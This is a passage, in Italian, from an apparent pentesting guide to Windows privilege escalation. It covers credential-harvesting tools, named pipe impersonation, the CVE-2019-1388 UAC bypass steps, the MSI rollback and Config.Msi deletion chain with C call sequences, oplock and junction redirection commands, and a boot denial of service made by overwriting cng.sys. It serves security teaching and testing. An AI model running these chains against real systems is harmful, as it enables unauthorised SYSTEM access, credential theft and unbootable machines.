[**Lazagne**](https://github.com/AlessandroZ/LaZagne) è un altro ottimo strumento per estrarre password da un sistema.

Lo strumento [**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) cerca **sessioni**, **nomi utente** e **password** di diversi strumenti che salvano questi dati in testo in chiaro (PuTTY, WinSCP, FileZilla, SuperPuTTY e RDP)

```bash
Import-Module path\to\SessionGopher.ps1;
Invoke-SessionGopher -Thorough
Invoke-SessionGopher -AllDomain -o
Invoke-SessionGopher -AllDomain -u domain.com\adm-arvanaghi -p s3cr3tP@ss
```

## <span class="translation-source-anchor" id="leaked-handlers"></span>Gestori trapelati

Immagina che **un processo in esecuzione come SYSTEM apra un nuovo processo** (`OpenProcess()`) con **accesso completo**. Lo stesso processo **crea anche un nuovo processo** (`CreateProcess()`) **con privilegi ridotti, ma ereditando tutti gli handle aperti del processo principale**.\
Quindi, se hai **accesso completo al processo con privilegi ridotti**, puoi acquisire l'**handle aperto al processo privilegiato creato** con `OpenProcess()` e **iniettare uno shellcode**.\
[Leggi questo esempio per saperne di più su **come rilevare e sfruttare questa vulnerabilità**.](leaked-handle-exploitation.md)\
[Leggi **quest'altro articolo per una spiegazione più completa su come testare e abusare di altri handle aperti di processi e thread ereditati con diversi livelli di autorizzazione (non solo accesso completo)**](http://dronesec.pw/blog/2019/08/22/exploiting-leaked-process-and-thread-handles/).

## <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Falsificazione dell'identità di un client Named Pipe

I segmenti di memoria condivisa, detti **pipe**, consentono la comunicazione tra processi e il trasferimento dei dati.

Windows offre una funzionalità chiamata **Named Pipe**, che consente a processi non correlati di condividere dati, anche attraverso reti diverse. È simile a un'architettura client/server, con ruoli definiti come **server della named pipe** e **client della named pipe**.

Quando un **client** invia dati attraverso una pipe, il **server** che ha configurato la pipe può **assumere l'identità** del **client**, a condizione che disponga dei diritti **SeImpersonate** necessari. Individuare un **processo privilegiato** che comunica tramite una pipe che puoi imitare offre l'opportunità di **ottenere privilegi più elevati** , assumendo l'identità di quel processo quando interagisce con la pipe che hai creato. Per istruzioni su come eseguire un attacco di questo tipo, puoi consultare le guide [**qui**](named-pipe-client-impersonation.md) e [**qui**](#from-high-integrity-to-system).

Inoltre, il seguente strumento consente di **intercettare la comunicazione di una named pipe con uno strumento come Burp:** [**https://github.com/gabriel-sztejnworcel/pipe-intercept**](https://github.com/gabriel-sztejnworcel/pipe-intercept) **e questo strumento consente di elencare e visualizzare tutte le pipe per individuare le escalation di privilegi** [**https://github.com/cyberark/PipeViewer**](https://github.com/cyberark/PipeViewer)

## <span class="translation-source-anchor" id="telephony-tapsrv-remote-dword-write-to-rce"></span>Scrittura remota di un DWORD tramite tapsrv per ottenere RCE

Il servizio Telephony (TapiSrv) in modalità server espone `\\pipe\\tapsrv` (MS-TRP). Un client remoto autenticato può abusare del percorso degli eventi asincroni basato su mailslot per trasformare `ClientAttach` in una **scrittura di 4 byte** arbitraria su qualsiasi file esistente scrivibile da `NETWORK SERVICE`, quindi ottenere i diritti di amministratore di Telephony e caricare una DLL arbitraria come servizio. Flusso completo:

- `ClientAttach` con `pszDomainUser` impostato su un percorso esistente scrivibile → il servizio lo apre tramite `CreateFileW(..., OPEN_EXISTING)` e lo usa per le scritture degli eventi asincroni.
- Ogni evento scrive in quell'handle il valore `InitContext`, controllato dall'autore dell'attacco, proveniente da `Initialize`. Registra un'applicazione di linea con `LRegisterRequestRecipient` (`Req_Func 61`), attiva `TRequestMakeCall` (`Req_Func 121`), recupera i dati tramite `GetAsyncEvents` (`Req_Func 0`), quindi annulla la registrazione e arresta il servizio per ripetere le scritture in modo deterministico.
- Aggiungiti a `[TapiAdministrators]` in `C:\Windows\TAPI\tsec.ini`, riconnettiti, quindi chiama `GetUIDllName` con il percorso di una DLL arbitraria per eseguire `TSPI_providerUIIdentify` come `NETWORK SERVICE`.

Maggiori dettagli:

{{#ref}}
telephony-tapsrv-arbitrary-dword-write-to-rce.md
{{#endref}}

## <span class="translation-source-anchor" id="misc"></span>Varie

### <span class="translation-source-anchor" id="file-extensions-that-could-execute-stuff-in-windows"></span>Estensioni di file che possono eseguire codice in Windows

Consulta la pagina **[https://filesec.io/](https://filesec.io/)**

### <span class="translation-source-anchor" id="protocol-handler--shellexecute-abuse-via-markdown-renderers"></span>Abuso di gestori di protocollo e ShellExecute tramite renderer Markdown

I link Markdown cliccabili inoltrati a `ShellExecuteExW` possono attivare gestori URI pericolosi (`file:`, `ms-appinstaller:` o qualsiasi schema registrato) ed eseguire file controllati da un aggressore come utente corrente. Vedi:

{{#ref}}
../protocol-handler-shell-execute-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="monitoring-command-lines-for-passwords"></span>**Monitorare le righe di comando alla ricerca di password**

Quando si ottiene una shell come utente, potrebbero esserci attività pianificate o altri processi in esecuzione che **passano credenziali nella riga di comando**. Lo script qui sotto acquisisce le righe di comando dei processi ogni due secondi e confronta lo stato corrente con quello precedente, mostrando eventuali differenze.

```bash
while($true)
{
  $process = Get-WmiObject Win32_Process | Select-Object CommandLine
  Start-Sleep 1
  $process2 = Get-WmiObject Win32_Process | Select-Object CommandLine
  Compare-Object -ReferenceObject $process -DifferenceObject $process2
}
```

## <span class="translation-source-anchor" id="stealing-passwords-from-processes"></span>Rubare password dai processi

## <span class="translation-source-anchor" id="from-low-priv-user-to-ntauthority-system-cve-2019-1388--uac-bypass"></span>Da utente con privilegi bassi a NT\AUTHORITY SYSTEM (CVE-2019-1388) / bypass UAC

Se si ha accesso all'interfaccia grafica (tramite console o RDP) e UAC è abilitato, in alcune versioni di Microsoft Windows è possibile eseguire un terminale o qualsiasi altro processo, ad esempio "NT\AUTHORITY SYSTEM", da un utente senza privilegi.

Ciò consente di aumentare i privilegi e aggirare UAC contemporaneamente, sfruttando la stessa vulnerabilità. Inoltre, non è necessario installare nulla e il binario usato durante il processo è firmato e distribuito da Microsoft.

Alcuni dei sistemi interessati sono i seguenti:

```
SERVER
======

Windows 2008r2	7601	** link OPENED AS SYSTEM **
Windows 2012r2	9600	** link OPENED AS SYSTEM **
Windows 2016	14393	** link OPENED AS SYSTEM **
Windows 2019	17763	link NOT opened


WORKSTATION
===========

Windows 7 SP1	7601	** link OPENED AS SYSTEM **
Windows 8		9200	** link OPENED AS SYSTEM **
Windows 8.1		9600	** link OPENED AS SYSTEM **
Windows 10 1511	10240	** link OPENED AS SYSTEM **
Windows 10 1607	14393	** link OPENED AS SYSTEM **
Windows 10 1703	15063	link NOT opened
Windows 10 1709	16299	link NOT opened
```

Per sfruttare questa vulnerabilità, è necessario seguire questi passaggi:

```
1) Right click on the HHUPD.EXE file and run it as Administrator.

2) When the UAC prompt appears, select "Show more details".

3) Click "Show publisher certificate information".

4) If the system is vulnerable, when clicking on the "Issued by" URL link, the default web browser may appear.

5) Wait for the site to load completely and select "Save as" to bring up an explorer.exe window.

6) In the address path of the explorer window, enter cmd.exe, powershell.exe or any other interactive process.

7) You now will have an "NT\AUTHORITY SYSTEM" command prompt.

8) Remember to cancel setup and the UAC prompt to return to your desktop.
```

Tutti i file e le informazioni necessari sono disponibili nel seguente repository GitHub:

https://github.com/jas502n/CVE-2019-1388<sup>[[35]](#references)</sup>

## <span class="translation-source-anchor" id="from-administrator-medium-to-high-integrity-level--uac-bypass"></span>Da Amministratore con livello di integrità medio a livello di integrità alto / bypass UAC

Leggi questo per **scoprire i livelli di integrità**:


{{#ref}}
integrity-levels.md
{{#endref}}

Quindi **leggi questo per scoprire UAC e i bypass di UAC:**


{{#ref}}
../authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="upload-directory-junctions-into-a-served-root"></span>Caricare junction di directory in una directory radice servita

Un'applicazione può creare una sottodirectory di caricamento con un nome prevedibile, scrivervi un nome file fornito dal chiamante e quindi elaborare il file. Se un utente con privilegi bassi può rimuovere e sostituire tale sottodirectory con una junction NTFS prima della scrittura lato server, la scrittura potrebbe seguire la junction e raggiungere una directory pubblicata sul web. Uno script inserito in quella posizione può essere eseguito con l'identità del servizio web, se il server esegue quel tipo di file. Si tratta di una possibilità di scrittura arbitraria specifica dell'applicazione; una directory di caricamento scrivibile o una junction già esistente, da sole, non la dimostrano.

Verifica l'esatta costruzione del percorso e la tempistica nel gestore di caricamento, i diritti effettivi dell'utente per eliminare e creare la sottodirectory, gli ACL effettivi della destinazione, se il processo di scrittura segue i punti di analisi e se il server web esegue i file in quella destinazione. Verifica separatamente le identità dei processi di scrittura e del server web. Un inventario passivo può mostrare gli ACL delle directory e i metadati dei punti di analisi, ma non può stabilire il comportamento del gestore né un'eventuale sostituzione futura con una junction. Se l'esecuzione avviene con un account di servizio, esamina il **token effettivo del processo** prima di prendere in considerazione un percorso distinto basato sui privilegi del token.

## <span class="translation-source-anchor" id="wnf-triggered-privileged-scheduled-task-cleanup"></span>Pulizia di attività pianificate con privilegi elevati attivata da WNF

Un'attività pianificata che impedisce l'esecuzione manuale può comunque esporre un trigger accessibile senza privilegi. Quando si verifica un'attività con privilegi elevati, esportane l'XML ed esamina **tutti** i trigger, oltre alla DACL, al principal e all'azione dell'attività. In particolare, un `WnfStateChangeTrigger` identifica uno stato di Windows Notification Facility (WNF); se tale stato securizzabile consente all'utente corrente di pubblicare un aggiornamento, l'utente può avviare indirettamente l'attività con l'identità configurata, nonostante `<AllowStartOnDemand>false</AllowStartOnDemand>`.<sup>[[43]](#references)</sup>

Ad esempio, l'attività Recall `\Microsoft\Windows\WindowsAI\Recall\PolicyConfiguration` veniva eseguita come SYSTEM, accettava da un utente standard aggiornamenti allo stato WNF `7508BCA32C079E41` e quindi esaminava `%LOCALAPPDATA%\CoreAIPlatform.00\UKP\{GUID}` anche quando Recall era disabilitato.<sup>[[43]](#references)</sup>

```powershell
schtasks /query /tn "<TASK>" /xml > task.xml
Select-String -Path .\task.xml -Pattern 'WnfStateChangeTrigger|StateName|UserId|ClassId|AllowStartOnDemand'
```

Per verificare la raggiungibilità, risolvi `ZwUpdateWnfStateData` da `ntdll.dll`, invia un aggiornamento vuoto per il nome dello stato di otto byte e confronta lo stato restituito con i dati dell'ultima esecuzione dell'attività o con l'attività di Procmon. La sonda ridotta seguente usa la sequenza di byte dell'esempio dell'attività Recall; sostituisci i byte con quelli esportati per l'attività da testare.<sup>[[43]](#references)</sup>

```c
#include <windows.h>
#include <winternl.h>
typedef NTSTATUS (WINAPI *UpdateWnf)(PVOID,PVOID,ULONG,PVOID,PVOID,PVOID,ULONG);
int main(void) {
    unsigned char stateName[8] = {0x75,0x08,0xBC,0xA3,0x2C,0x07,0x9e,0x41};
    HMODULE ntdll = LoadLibraryW(L"ntdll.dll");
    UpdateWnf update = (UpdateWnf)GetProcAddress(ntdll, "ZwUpdateWnfStateData");
    if (!update) return 1;
    return update(stateName, NULL, 0, NULL, NULL, NULL, 0) < 0;
}
```

### <span class="translation-source-anchor" id="turning-recursive-cleanup-into-privileged-deletion"></span>Trasformare la pulizia ricorsiva in un'eliminazione con privilegi elevati

L'elemento utile non è il solo trigger, ma una routine di pulizia con privilegi elevati che accetta una directory controllata dall'utente malintenzionato. Traccia l'operazione dall'enumerazione alla modifica finale: individuazione di profili/sessioni, elementi figlio selezionati tramite caratteri jolly, `SHCreateItemFromParsingName` e `IFileOperation::DeleteItem` sono forti indizi che un percorso già verificato verrà poi attraversato ricorsivamente. Se gli elementi discendenti non vengono aperti in relazione a handle di directory attendibili e convalidati prima dell'eliminazione, un utente malintenzionato può modificare la risoluzione del percorso tra l'enumerazione e l'utilizzo.<sup>[[43]](#references)</sup>

Abbina il trigger WNF alla [sostituzione tramite oplock, junction e collegamento simbolico di Object Manager](#from-folder-contents-delete-to-system-eop) descritta di seguito: l'oplock sospende il processo di pulizia dopo che ha selezionato l'elemento figlio legittimo, mentre l'elemento antenato scrivibile viene sostituito, in modo che l'eliminazione con privilegi elevati, una volta ripresa, risolva il percorso tramite `\RPC Control` fino alla destinazione protetta. Nella catena Recall, ciò ha prodotto l'eliminazione da parte di SYSTEM di `C:\Config.Msi` richiesta dalla tecnica documentata di rollback MSI.<sup>[[31]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="nested-descendants-bypass-shallow-reparse-point-fixes"></span>Gli elementi discendenti annidati aggirano le correzioni superficiali dei punti di analisi

Convalidare solo la radice controllata dall'utente malintenzionato e il suo elemento figlio immediato non protegge da un'eliminazione ricorsiva basata sul percorso. Lascia legittimi gli oggetti verificati e sposta la sostituzione tramite junction/oplock in un ulteriore elemento figlio al loro interno; `IFileOperation::DeleteItem` raggiungerà infine l'elemento discendente non convalidato e seguirà la nuova destinazione. CVE-2026-20941 è stata causata proprio da questa categoria di correzione incompleta: la prima patch di Recall convalidava `UKP` e la directory con nome nel formato GUID, ma manteneva la precedente operazione di eliminazione ricorsiva.<sup>[[43]](#references)</sup>

La procedura sicura consiste nell'aprire **ogni elemento discendente** in relazione a un handle di directory già attendibile, ottenere e verificare il percorso/oggetto finale risolto e applicare la disposizione di eliminazione a tale handle verificato. Non convalidare un prefisso per poi tornare a un'eliminazione ricorsiva basata sul percorso. Durante la revisione della patch, esamina anche le strutture nel punto effettivo della chiamata: in questo caso, l'ispezione in fase di esecuzione di `OBJECT_ATTRIBUTES` in `NtCreateFile` ha mostrato un `RootDirectory` non nullo e un nome relativo `{GUID}\\secure_file.lock`, smentendo l'output fuorviante del decompilatore che suggeriva una seconda primitiva `FILE_DELETE_ON_CLOSE`.<sup>[[43]](#references)</sup>

## <span class="translation-source-anchor" id="from-arbitrary-folder-deletemoverename-to-system-eop"></span>Dall'eliminazione/spostamento/rinomina di cartelle arbitrarie all'elevazione di privilegi a SYSTEM

La tecnica descritta [**in questo post del blog**](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks) con codice di exploit [**disponibile qui**](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs).<sup>[[31]](#references)[[32]](#references)</sup>

L’attacco consiste essenzialmente nello sfruttare la funzionalità di rollback di Windows Installer per sostituire file legittimi con file dannosi durante il processo di disinstallazione. A questo scopo, l’attaccante deve creare un **programma di installazione MSI dannoso** , che verrà usato per dirottare la cartella `C:\Config.Msi`, che verrà poi usata da Windows Installer per archiviare i file di rollback durante la disinstallazione di altri pacchetti MSI; i file di rollback saranno stati modificati in modo da contenere il payload dannoso.

### <span class="translation-source-anchor" id="windows-installer-com-cleanup-path-injection-cve-2025-27727"></span>Iniezione del percorso di pulizia COM di Windows Installer (CVE-2025-27727)

Un client con privilegi limitati può raggiungere il servizio `msiexec.exe` in esecuzione come SYSTEM tramite l’oggetto COM `CMsiConfigurationManager` (CLSID/IID `{000C101C-0000-0000-C000-000000000046}`). Il reverse engineering ha identificato le chiamate `IMsiServer` pertinenti: `MsiBeginTransactionW` all’offset vtable `0xA0`, `SetEEUIDirectoryAndFilter` all’offset `0xC8` e `CleanupTempPackages` all’offset `0x50`. Questi nomi e offset sono stati ricavati tramite reverse engineering e possono variare tra le diverse build.<sup>[[41]](#references)</sup>

Per un utente non amministratore, `SetEEUIDirectoryAndFilter` impersona il chiamante solo durante l’apertura del percorso fornito con `DELETE`, `FILE_FLAG_BACKUP_SEMANTICS` e `FILE_FLAG_OPEN_REPARSE_POINT`. Ciò dimostra che il chiamante può eliminare la directory ed evita di seguire un punto di analisi, ma **non** associa l’oggetto file verificato alla successiva operazione di pulizia né dimostra che sia stato creato da Windows Installer.<sup>[[41]](#references)</sup>

Dopo `MsiBeginTransactionW`, `SetEEUIDirectoryAndFilter` pianifica il percorso come cartella, indipendentemente dall’argomento di filtro fornito dal chiamante. Il servizio scrive un valore `REG_DWORD` denominato sotto `HKLM\Software\Microsoft\Windows\CurrentVersion\Installer\TempPackages`: il nome del valore è il percorso controllato dal chiamante e il dato `0x00000002` indica il flag di cartella. `CleanupTempPackages(NULL, FALSE)` avvia quindi direttamente la pulizia. Il worker con privilegi elevati enumera i valori del registro e passa le voci di tipo cartella a `FDeleteFolder` ricorsivo, senza verificare la provenienza del percorso. Se la rimozione normale non riesce, il codice chiama anche `LockdownPath`, cancella gli attributi del file e riprova.<sup>[[41]](#references)</sup>

La sequenza minima di chiamate ricostruita da `msi.dll` è:<sup>[[41]](#references)</sup>

```c
CreateDirectoryW(L"C:\\Config.Msi", NULL);
HANDLE hDir = CreateFileW(L"C:\\Config.Msi",
    GENERIC_READ | WRITE_DAC | READ_CONTROL | DELETE,
    FILE_SHARE_READ, NULL, OPEN_EXISTING,
    FILE_FLAG_BACKUP_SEMANTICS, NULL);
CMsiConfigurationManager *server = CreateMsiServer();
server->MsiBeginTransactionW(L"PoC", 0, hWnd, &hTransaction);
server->SetEEUIDirectoryAndFilter(L"C:\\Config.Msi", 0);
server->CleanupTempPackages(NULL, FALSE);
```

La primitiva utile consiste nel riutilizzo del percorso, non nel reindirizzamento tramite junction. Registra una cartella `C:\Config.Msi` creata dall’attaccante, rimuovila e lascia che Windows Installer ricrei successivamente lo stesso percorso con dati di rollback protetti. La pulizia si fida del nome obsoleto `TempPackages` ed elimina la nuova directory come SYSTEM. Questo aggira la protezione prevista da `FILE_FLAG_OPEN_REPARSE_POINT` e la mitigazione basata sulla fiducia nei reindirizzamenti, perché non è necessario alcun punto di analisi.<sup>[[41]](#references)</sup>

Questa primitiva di eliminazione si inserisce nella catena di rollback descritta di seguito: conserva il record separato `Installer\Folders`, elimina la directory protetta `C:\Config.Msi`, ricreala con una DACL NULL e mantieni un handle con autorizzazione `WRITE_DAC` prima che il programma di installazione rafforzi la DACL. L’handle aperto in precedenza può ripristinare una DACL permissiva con `NtSetSecurityObject`, dopodiché il file `.rbs` generato può essere sostituito prima che il rollback riprenda.<sup>[[41]](#references)</sup>

Microsoft ha corretto il problema impedendo a `CMsiTransaction::SetEEUIDirectoryAndFilter` di chiamare `ScheduleFileOrFolderDelete` quando è abilitato il nuovo feature gate. La chiamata COM può ancora restituire esito positivo, ma il percorso controllato dall’attaccante non viene più inserito in `TempPackages`. Installa gli aggiornamenti di sicurezza di Windows dell’aprile 2025, invece di usare l’esito positivo del metodo come verifica dell’applicazione della patch.<sup>[[41]](#references)[[42]](#references)</sup>

La tecnica riassunta è la seguente:

1. **Fase 1 – Preparazione del dirottamento (lasciare `C:\Config.Msi` vuota)**

- Passaggio 1: installare il file MSI
    - Creare un file `.msi` che installi un file innocuo (ad es. `dummy.txt`) in una cartella scrivibile (`TARGETDIR`).
    - Contrassegnare il programma di installazione come **"Conforme a UAC"**, così che un **utente non amministratore** possa eseguirlo.
    - Mantenere aperto un **handle** sul file dopo l'installazione.

- Passaggio 2: avviare la disinstallazione
    - Disinstallare lo stesso file `.msi`.
    - Il processo di disinstallazione inizia a spostare i file in `C:\Config.Msi` e a rinominarli in file `.rbf` (backup di rollback).
    - **Interrogare l'handle del file aperto** usando `GetFinalPathNameByHandle` per rilevare quando il file diventa `C:\Config.Msi\<random>.rbf`.

- Passaggio 3: sincronizzazione personalizzata
    - Il file `.msi` include un'**azione di disinstallazione personalizzata (`SyncOnRbfWritten`)** che:
        - Segnala quando il file `.rbf` è stato scritto.
        - Quindi **attende** un altro evento prima di proseguire con la disinstallazione.

- Passaggio 4: impedire l'eliminazione del file `.rbf`
    - Quando viene segnalato, **aprire il file `.rbf`** senza `FILE_SHARE_DELETE` — questo **ne impedisce l'eliminazione**.
    - Quindi **inviare un segnale di risposta** per consentire il completamento della disinstallazione.
    - Windows Installer non riesce a eliminare il file `.rbf` e, non potendone eliminare tutti i contenuti, **`C:\Config.Msi` non viene rimossa**.

- Passaggio 5: eliminare manualmente il file `.rbf`
    - L'utente (attaccante) elimina manualmente il file `.rbf`.
    - A questo punto **`C:\Config.Msi` è vuota**, pronta per essere dirottata.

> A questo punto, **attivare la vulnerabilità che consente l'eliminazione arbitraria di cartelle a livello SYSTEM** per eliminare `C:\Config.Msi`.

2. **Fase 2 – Sostituzione degli script di rollback con script malevoli**

- Passaggio 6: ricreare `C:\Config.Msi` con ACL deboli
    - Ricreare autonomamente la cartella `C:\Config.Msi`.
    - Imposta **ACL deboli** (ad es. Everyone:F) e **mantieni aperto un handle** con `WRITE_DAC`.

- Passaggio 7: esegui un'altra installazione
    - Installa di nuovo il file `.msi` con:
        - `TARGETDIR`: percorso scrivibile.
        - `ERROROUT`: una variabile che provoca un errore forzato.
    - Questa installazione verrà usata per attivare di nuovo il **rollback** , che legge `.rbs` e `.rbf`.

- Passaggio 8: monitora la comparsa di `.rbs`
    - Usa `ReadDirectoryChangesW` per monitorare `C:\Config.Msi` finché non compare un nuovo file `.rbs`.
    - Acquisiscine il nome file.

- Passaggio 9: sincronizza prima del rollback
    - Il file `.msi` contiene un'**azione di installazione personalizzata (`SyncBeforeRollback`)** che:
        - Segnala un evento quando viene creato il file `.rbs`.
        - Quindi **attende** prima di proseguire.

- Passaggio 10: riapplica ACL deboli
    - Dopo aver ricevuto l'evento `.rbs created`:
        - Windows Installer **riapplica ACL robuste** a `C:\Config.Msi`.
        - Ma, poiché hai ancora un handle con `WRITE_DAC`, puoi **riapplicare ACL deboli** .

> Le ACL vengono **applicate solo all'apertura dell'handle**, quindi puoi ancora scrivere nella cartella.

- Passaggio 11: inserisci file `.rbs` e `.rbf` falsi
    - Sovrascrivi il file `.rbs` con uno **script di rollback falso** che ordina a Windows di:
        - Ripristinare il tuo file `.rbf` (DLL malevola) in un **percorso con privilegi elevati** (ad es. `C:\Program Files\Common Files\microsoft shared\ink\HID.DLL`).
    - Inserire il tuo file `.rbf` falso, contenente una **DLL malevola con payload a livello SYSTEM**.

- Passaggio 12: attiva il rollback
    - Segnala l'evento di sincronizzazione affinché il programma di installazione riprenda.
    - Un’**azione personalizzata di tipo 19 (`ErrorOut`)** è configurata per **causare intenzionalmente il fallimento dell’installazione** in un punto preciso.
    - Questo fa **iniziare il rollback**.

- Passaggio 13: SYSTEM installa la DLL
    - Programma di installazione di Windows:
        - Legge il tuo file `.rbs` malevolo.
        - Copia la tua DLL `.rbf` nella posizione di destinazione.
    - Ora hai la tua **DLL malevola in un percorso caricato da SYSTEM**.

- Ultimo passaggio: eseguire codice come SYSTEM
    - Esegui un **binario attendibile con elevazione automatica** (ad es. `osk.exe`) che carica la DLL di cui hai dirottato il caricamento.
    - **Ed ecco il risultato**: il tuo codice viene eseguito **come SYSTEM**.


### <span class="translation-source-anchor" id="from-arbitrary-file-deletemoverename-to-system-eop"></span>Dall’eliminazione/spostamento/ridenominazione di file arbitrari all’EoP come SYSTEM

La tecnica principale di rollback MSI (quella precedente) presuppone che tu possa eliminare un’**intera cartella** (ad es. `C:\Config.Msi`). Ma cosa succede se la tua vulnerabilità consente solo l’**eliminazione arbitraria di file** ?

Potresti sfruttare gli **interni di NTFS**: ogni cartella ha un flusso di dati alternativo nascosto chiamato:

```
C:\SomeFolder::$INDEX_ALLOCATION
```

Questo flusso memorizza i **metadati dell’indice** della cartella.

Quindi, se **elimini il flusso `::$INDEX_ALLOCATION`** di una cartella, NTFS **rimuove l’intera cartella** dal file system.

Puoi farlo usando le API standard per l’eliminazione di file, come:
```c
DeleteFileW(L"C:\\Config.Msi::$INDEX_ALLOCATION");
```

> Anche se chiami un’API per eliminare un *file* , questa **elimina la cartella stessa**.

### <span class="translation-source-anchor" id="from-folder-contents-delete-to-system-eop"></span>Dall’eliminazione del contenuto di una cartella all’EoP come SYSTEM
E se la tua primitiva non consente di eliminare file o cartelle arbitrari, ma **consente di eliminare il contenuto di una cartella controllata da un aggressore**?

1. Passaggio 1: prepara una cartella e un file esca
- Crea: `C:\temp\folder1`
- Al suo interno: `C:\temp\folder1\file1.txt`

2. Passaggio 2: applica un **oplock** a `file1.txt`
- L’oplock **sospende l’esecuzione** quando un processo con privilegi tenta di eliminare `file1.txt`.

```c
// pseudo-code
RequestOplock("C:\\temp\\folder1\\file1.txt");
WaitForDeleteToTriggerOplock();
```

3. Passaggio 3: attiva un processo SYSTEM (ad es., `SilentCleanup`)
- Questo processo esegue la scansione delle cartelle (ad es., `%TEMP%`) e tenta di eliminarne il contenuto.
- Quando raggiunge `file1.txt`, si attiva l'**oplock** e passa il controllo alla callback.

4. Passaggio 4: all'interno della callback dell'oplock – reindirizza l'eliminazione

- Opzione A: sposta `file1.txt` altrove
    - In questo modo si svuota `folder1` senza interrompere l'oplock.
    - Non eliminare direttamente `file1.txt`: l'oplock verrebbe rilasciato prematuramente.

- Opzione B: converti `folder1` in una **junction**:

```bash
# folder1 is now a junction to \RPC Control (non-filesystem namespace)
mklink /J C:\temp\folder1 \\?\GLOBALROOT\RPC Control
```

- Opzione C: crea un **collegamento simbolico** in `\RPC Control`:
```bash
# Make file1.txt point to a sensitive folder stream
CreateSymlink("\\RPC Control\\file1.txt", "C:\\Config.Msi::$INDEX_ALLOCATION")
```

> In questo modo si prende di mira il flusso interno NTFS che contiene i metadati della cartella: eliminarlo significa eliminare la cartella.

5. Passaggio 5: rilascia l'oplock
- Il processo SYSTEM continua e tenta di eliminare `file1.txt`.
- Ma ora, a causa della junction e del collegamento simbolico, sta eliminando in realtà:
```
C:\Config.Msi::$INDEX_ALLOCATION
```

**Risultato**: SYSTEM elimina `C:\Config.Msi`.

### <span class="translation-source-anchor" id="from-arbitrary-folder-create-to-permanent-dos"></span>Dalla creazione di cartelle arbitrarie al DoS permanente

Sfrutta una primitiva che consente di **creare una cartella arbitraria come SYSTEM/amministratore** , anche se **non puoi scrivere file** o **impostare autorizzazioni permissive**.

Crea una **cartella** (non un file) con il nome di un **driver Windows critico**, ad es.:
```
C:\Windows\System32\cng.sys
```

- Questo percorso corrisponde normalmente al driver in modalità kernel `cng.sys`.
- Se **la crei in anticipo come cartella**, Windows non riuscirà a caricare il driver effettivo all'avvio.
- A quel punto, Windows tenta di caricare `cng.sys` durante l'avvio.
- Rileva la cartella, **non riesce a individuare il driver effettivo** e **si arresta in modo anomalo o interrompe l'avvio**.
- **Non esiste alcun ripiego** né **alcuna procedura di ripristino** senza un intervento esterno (ad es., riparazione dell'avvio o accesso al disco).

### <span class="translation-source-anchor" id="from-privileged-logbackup-paths--om-symlinks-to-arbitrary-file-overwrite--boot-dos"></span>Da percorsi privilegiati per log/backup e collegamenti simbolici OM alla sovrascrittura di file arbitrari / DoS all'avvio

Quando un **servizio con privilegi elevati** scrive log/esportazioni in un percorso letto da una **configurazione modificabile**, reindirizza quel percorso con **collegamenti simbolici di Object Manager + punti di montaggio NTFS** per trasformare la scrittura privilegiata in una sovrascrittura arbitraria (anche **senza** SeCreateSymbolicLinkPrivilege).<sup>[[15]](#references)</sup>

**Requisiti**
- Il file di configurazione che memorizza il percorso di destinazione è scrivibile dall'autore dell'attacco (ad es. `%ProgramData%\...\.ini`).
- Possibilità di creare un punto di montaggio in `\RPC Control` e un collegamento simbolico a un file OM (i [symboliclink-testing-tools](https://github.com/googleprojectzero/symboliclink-testing-tools) di James Forshaw).<sup>[[16]](#references)[[17]](#references)</sup>
- Un'operazione con privilegi che scrive in quel percorso (log, esportazione, report).

**Esempio di catena**
1. Leggere il file di configurazione per recuperare la destinazione dei log con privilegi, ad es. `SMSLogFile=C:\users\iconics_user\AppData\Local\Temp\logs\log.txt` in `C:\ProgramData\ICONICS\IcoSetup64.ini`.
2. Reindirizzare il percorso senza privilegi di amministratore:
```cmd
mkdir C:\users\iconics_user\AppData\Local\Temp\logs
CreateMountPoint C:\users\iconics_user\AppData\Local\Temp\logs \RPC Control
CreateSymlink "\\RPC Control\\log.txt" "\\??\\C:\\Windows\\System32\\cng.sys"
```
3. Attendere che il componente con privilegi scriva il log (ad es., un amministratore attiva «invia SMS di prova»). La scrittura finirà in `C:\Windows\System32\cng.sys`.
4. Esaminare il file di destinazione sovrascritto (con un parser esadecimale/PE) per confermare il danneggiamento; il riavvio forza Windows a caricare il driver manomesso → **DoS con ciclo di avvio infinito**. Questo approccio si applica anche a qualsiasi file protetto che un servizio con privilegi apra in scrittura.

> Normalmente `cng.sys` viene caricato da `C:\Windows\System32\drivers\cng.sys`, ma se esiste una copia in `C:\Windows\System32\cng.sys`, potrebbe essere caricata per prima, rendendola una destinazione affidabile per un DoS causato da dati danneggiati.



## <span class="translation-source-anchor" id="from-high-integrity-to-system"></span>**Da integrità elevata a SYSTEM**

### <span class="translation-source-anchor" id="new-service"></span>**Nuovo servizio**

Se il processo è già in esecuzione con integrità elevata, il **percorso verso SYSTEM** può essere semplice: basta **creare ed eseguire un nuovo servizio**:

```
sc create newservicename binPath= "C:\windows\system32\notepad.exe"
sc start newservicename
```

> [!TIP]
> Quando si crea il binario di un servizio, assicurarsi che sia un servizio valido oppure che il binario esegua rapidamente le azioni necessarie, perché verrà terminato dopo 20 secondi se non è un servizio valido.

### AlwaysInstallElevated

Da un processo con integrità elevata, si può provare ad **abilitare le voci del Registro di sistema AlwaysInstallElevated** e a **installare** una shell inversa usando un wrapper _**.msi**_ .\
[Qui trovi maggiori informazioni sulle chiavi del Registro di sistema coinvolte e su come installare un pacchetto _.msi_ .](#alwaysinstallelevated)

### <span class="translation-source-anchor" id="high--seimpersonate-privilege-to-system"></span>Da High Integrity + privilegio SeImpersonate a System

**Puoi** [**trovare il codice qui**](seimpersonate-from-high-to-system.md).

### <span class="translation-source-anchor" id="from-sedebug--seimpersonate-to-full-token-privileges"></span>Da SeDebug + SeImpersonate ai privilegi di token completi

Se disponi di questi privilegi del token (probabilmente li troverai in un processo già con integrità elevata), il privilegio SeDebug ti consentirà di **aprire quasi tutti i processi** (tranne quelli protetti), **copiare il token** del processo e creare un **processo arbitrario con quel token**.\
Con questa tecnica, di solito si **seleziona un processo qualsiasi in esecuzione come SYSTEM con tutti i privilegi del token** (_sì, è possibile trovare processi SYSTEM che non dispongono di tutti i privilegi del token_).\
